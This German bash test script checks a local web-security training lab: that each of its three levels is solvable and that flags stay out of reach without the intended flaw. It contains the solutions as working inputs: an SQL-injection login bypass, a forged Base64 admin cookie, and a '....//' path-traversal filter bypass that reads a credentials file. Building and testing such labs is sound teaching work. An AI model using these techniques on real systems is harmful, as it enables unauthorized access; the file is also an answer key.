#!/usr/bin/env bash
# Prüft, dass die Lab-Level lösbar sind (die Lücken also wirklich existieren)
# und dass die Flags nicht ohne Lücke zu bekommen sind.
# ENTHÄLT DIE LÖSUNGEN – vor dem Spielen nicht lesen.
# Aufruf: tests/lab.sh [BASE_URL]   (Standard: http://127.0.0.1:8088)
set -u

BASE="${1:-http://127.0.0.1:8088}"
WORK="$(mktemp -d)"
command -v cygpath >/dev/null && WORK="$(cygpath -m "$WORK")"
trap 'rm -rf "$WORK"' EXIT
fails=0
ok()  { echo "  ok   $1"; }
bad() { echo "  FAIL $1"; fails=$((fails + 1)); }

for _ in $(seq 1 30); do
    [ "$(curl -s -o /dev/null -w '%{http_code}' "$BASE/")" = 200 ] && break
    sleep 1
done
echo "Lab-Test gegen $BASE"

flag_of() { grep -o 'FLAG{[0-9a-f]*}' | head -1; }
submit()  { # jar level flag -> Antwortseite
    curl -s -b "$1" -c "$1" -d "level=$2" --data-urlencode "flag=$3" "$BASE/"
}

echo "Level 1"
J="$WORK/l1"
page=$(curl -s -b "$J" -c "$J" -d 'username=gast' -d 'password=gast' "$BASE/level1/")
if grep -q 'Eingeloggt als <strong>gast' <<<"$page" && [ -z "$(flag_of <<<"$page")" ]; then
    ok "Gast sieht keine Flag"; else bad "Gast-Login"; fi
page=$(curl -s -c "$J.x" -d 'username=admin' -d 'password=falsch' "$BASE/level1/")
if [ -z "$(flag_of <<<"$page")" ]; then ok "falsches Passwort liefert keine Flag"; else bad "Flag ohne Lücke"; fi
page=$(curl -s -c "$J.e" --data-urlencode "username='" -d 'password=x' "$BASE/level1/")
if grep -q 'Datenbankfehler' <<<"$page"; then ok "SQL-Fehler wird angezeigt (Hinweis)"; else bad "kein SQL-Fehler sichtbar"; fi

rm -f "$J"
page=$(curl -s -b "$J" -c "$J" --data-urlencode "username=admin'--" -d 'password=x' "$BASE/level1/")
flag=$(flag_of <<<"$page")
if [ -n "$flag" ]; then ok "SQL-Injection liefert die Flag"; else bad "Exploit funktioniert nicht"; fi

if grep -q 'stimmt nicht' <<<"$(submit "$J" 1 'FLAG{falsch}')"; then ok "falsche Flag abgelehnt"; else bad "falsche Flag akzeptiert"; fi
if grep -q 'Level 1 gelöst' <<<"$(submit "$J" 1 "$flag")"; then ok "richtige Flag akzeptiert"; else bad "richtige Flag abgelehnt"; fi
if grep -q 'class="badge">gelöst' <<<"$(curl -s -b "$J" "$BASE/")"; then ok "Fortschritt gespeichert"; else bad "Fortschritt fehlt"; fi

echo "Level 2"
J="$WORK/l2"
page=$(curl -s -b "$J" -c "$J" -d 'username=gast' -d 'password=gast' "$BASE/level2/")
if grep -q 'Eingeloggt als <strong>gast' <<<"$page"; then ok "Gast-Login"; else bad "Gast-Login"; fi
page=$(curl -s -b "$J" "$BASE/level2/?page=admin")
if grep -q 'Zugriff verweigert' <<<"$page" && [ -z "$(flag_of <<<"$page")" ]; then
    ok "Gast kommt nicht in den Admin-Bereich"; else bad "Admin-Bereich offen"; fi
page=$(curl -s -d "username=admin' OR '1'='1" -d "password=' OR '1'='1" "$BASE/level2/")
if grep -q 'falsch' <<<"$page"; then ok "Login ist nicht per SQL-Injection zu umgehen"; else bad "Login angreifbar"; fi
cookie=$(awk '$6 == "l2_member" { print $7 }' "$J")
if [ "$(printf '%s' "$cookie" | base64 -d 2>/dev/null)" = '{"user":"gast","admin":false}' ]; then
    ok "Cookie enthält Base64-JSON"; else bad "Cookie unerwartet: $cookie"; fi
forged=$(printf '%s' '{"user":"gast","admin":true}' | base64 | tr -d '\n')
page=$(curl -s -b "l2_member=$forged" "$BASE/level2/?page=admin")
flag=$(flag_of <<<"$page")
if [ -n "$flag" ]; then ok "gefälschter Cookie liefert die Flag"; else bad "Exploit funktioniert nicht"; fi
text_true=$(printf '%s' '{"user":"gast","admin":"true"}' | base64 | tr -d '\n')
page=$(curl -s -b "l2_member=$text_true" "$BASE/level2/?page=admin")
if [ -z "$(flag_of <<<"$page")" ]; then ok "\"true\" als Text reicht nicht"; else bad "String-Vergleich zu locker"; fi
if grep -q 'Level 2 gelöst' <<<"$(submit "$J" 2 "$flag")"; then ok "richtige Flag akzeptiert"; else bad "richtige Flag abgelehnt"; fi

echo "Level 3"
J="$WORK/l3"
doc() { curl -s -b "$J" -c "$J" -G --data-urlencode "datei=$1" "$BASE/level3/"; }
page=$(doc liesmich.txt)
if grep -q 'intern/' <<<"$page" && [ -z "$(flag_of <<<"$page")" ]; then
    ok "öffentliche Datei lesbar, verrät den Ordner"; else bad "liesmich.txt"; fi
page=$(doc ../intern/zugangsdaten.txt)
if grep -q 'nicht gefunden: oeffentlich/intern/zugangsdaten.txt' <<<"$page" && [ -z "$(flag_of <<<"$page")" ]; then
    ok "einfaches ../ wird entfernt (Fehlermeldung zeigt den Pfad)"; else bad "Filter fehlt"; fi
page=$(doc /var/lab/level3/intern/zugangsdaten.txt)
if grep -q 'Ungültiger Dateiname' <<<"$page"; then ok "absoluter Pfad abgelehnt"; else bad "absoluter Pfad"; fi
page=$(doc ....//....//level1.sqlite)
if [ -z "$(flag_of <<<"$page")" ]; then ok "Flags anderer Level nicht lesbar"; else bad "Flag von Level 1 lesbar"; fi
page=$(doc ....//intern/zugangsdaten.txt)
flag=$(flag_of <<<"$page")
if [ -n "$flag" ]; then ok "....// umgeht den Filter und liefert die Flag"; else bad "Exploit funktioniert nicht"; fi
if grep -q 'Level 3 gelöst' <<<"$(submit "$J" 3 "$flag")"; then ok "richtige Flag akzeptiert"; else bad "richtige Flag abgelehnt"; fi

echo
if [ "$fails" -eq 0 ]; then echo "Alle Prüfungen bestanden."; else echo "$fails Prüfung(en) fehlgeschlagen."; fi
exit "$fails"
